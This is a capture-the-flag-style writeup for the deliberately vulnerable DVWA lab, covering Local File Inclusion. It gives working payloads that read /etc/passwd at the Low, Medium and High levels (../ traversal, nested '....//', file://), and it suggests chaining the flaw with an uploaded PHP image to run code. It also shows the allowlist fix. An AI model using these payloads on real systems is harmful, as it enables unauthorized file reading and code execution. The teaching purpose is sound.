# File Inclusion (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | File Inclusion |
| **OWASP** | A03:2021 – Injection |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser, or `curl` |
| **You will learn** | How a page that includes files can be pointed at the wrong one |

## The idea

The File Inclusion page loads another file and shows it, picking the file from the address bar:

```
/vulnerabilities/fi/?page=include.php
```

The Low code uses your `page` value with no checks. If you control which file gets opened, you can open files you were never meant to see (this is **Local File Inclusion**, LFI). If the server allowed remote URLs, you could even make it run code from another site (**Remote File Inclusion**, RFI) — but on this DVWA `allow_url_include` is off, so we read local files.

Log in as `admin` / `password`, set the level in **DVWA Security**, then change the `page` value in the address bar.

## Low

```php
$file = $_GET[ 'page' ];
```

No checks at all. Walk up the folders to a system file with `../`:

```
?page=../../../../../../etc/passwd
```

Real output (first lines):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
_dvwa:x:102:102::/var/log/dvwa:/usr/sbin/nologin
```

Each `../` goes up one folder; enough of them reach the root, then down to `/etc/passwd`.

## Medium

Medium removes `http://`, `https://`, `../` and `..\`:

```php
$file = str_replace( array( "http://", "https://" ), "", $file );
$file = str_replace( array( "../", "..\\" ), "", $file );
```

Two easy ways around it:

**1. An absolute path** — it never uses `../`, so nothing is stripped:

```
?page=/etc/passwd
```

```
root:x:0:0:root:/root:/bin/bash
```

**2. Nest the dots.** `str_replace` runs once and doesn't look again, so `....//` becomes `../` *after* the removal:

```
?page=....//....//....//....//....//....//etc/passwd
```

```
root:x:0:0:root:/root:/bin/bash
```

## High

High says the name must start with `file`:

```php
if( !fnmatch( "file*", $file ) && $file != "include.php" ) {
    echo "ERROR: File not found!";
    exit;
}
```

A plain path is now rejected. But `fnmatch("file*", ...)` is happy with the `file://` wrapper, which also starts with `file`:

```
?page=file:///etc/passwd
```

```
root:x:0:0:root:/root:/bin/bash
```

A plain `?page=/etc/passwd` gives `ERROR: File not found!`, but the wrapper slips through the name check and still reads the file.

## The fix — Impossible

```php
$configFileNames = [ 'include.php', 'file1.php', 'file2.php', 'file3.php' ];
if( !in_array( $file, $configFileNames ) ) {
    echo "ERROR: File not found!";
    exit;
}
```

The page can only be one of a fixed **allowlist** of names. Anything else is refused before it is opened. The user never gets to choose a path — only to pick from a short, known list.

## Common mistakes

- **Not enough `../`.** Add more; extra ones do no harm once you reach the root.
- **Trying a remote URL for RFI.** `allow_url_include` is off here, so `?page=http://...` won't run remote code. Read local files instead.
- **Forgetting the wrapper at High.** The name must start with `file`, so `file://` is the trick.

## Practice

File Inclusion is the other half of the **File Upload (High)** trick: upload an image that hides PHP, then open it here with `?page=file:///...` to run it. Try chaining the two.

---

[← CSRF](../csrf/README.md) | [All DVWA writeups](../README.md) | [File Upload →](../file-upload/README.md)
